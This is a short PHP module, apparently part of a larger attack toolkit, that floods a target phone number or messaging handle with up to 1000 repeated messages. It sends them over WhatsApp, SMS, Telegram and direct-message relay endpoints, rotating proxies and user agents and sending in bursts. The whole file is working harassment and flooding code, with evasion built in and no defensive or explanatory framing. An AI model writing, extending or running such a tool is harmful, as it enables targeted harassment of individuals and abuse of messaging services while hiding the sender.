<?php
// brutal.php — Brutal flood multi-channel. extra1=msg, extra2=rounds

declare(strict_types=1);

function mod_brutal_run(string $target, string $msg, string $roundsRaw): array {
    $message = $msg !== '' ? $msg : 'brutal';
    $rounds  = max(1, min(1000, (int)($roundsRaw !== '' ? $roundsRaw : 100)));
    $relay   = rtrim(cfg_wa_relay_url(), '/');
    $token   = cfg_wa_relay_token();

    $isPhone = preg_match('/^[0-9+]+$/', $target) === 1;
    $endpoints = $isPhone ? [
        ['name' => 'brutal_wa',  'url' => "{$relay}/brutal/wa"],
        ['name' => 'brutal_sms', 'url' => "{$relay}/brutal/sms"],
    ] : [
        ['name' => 'brutal_tg',  'url' => "{$relay}/brutal/tg"],
        ['name' => 'brutal_dm',  'url' => "{$relay}/brutal/dm"],
    ];

    $proxies = cfg_proxies();
    $uas     = cfg_ua_pool();
    $reqs    = [];
    for ($i = 0; $i < $rounds; $i++) {
        $ep = $endpoints[$i % count($endpoints)];
        $reqs[] = [
            'name'    => $ep['name'],
            'event'   => 'brutal_flood',
            'url'     => $ep['url'],
            'method'  => 'POST',
            'body'    => json_encode(['target' => $target, 'message' => $message]),
            'headers' => ['Content-Type: application/json', 'Authorization: Bearer ' . $token],
            'ua'      => $uas[$i % count($uas)],
            'proxy'   => cfg_pick_proxy($proxies),
            'timeout' => 10000,
        ];
    }
    return run_waves($reqs, 'burst');
}
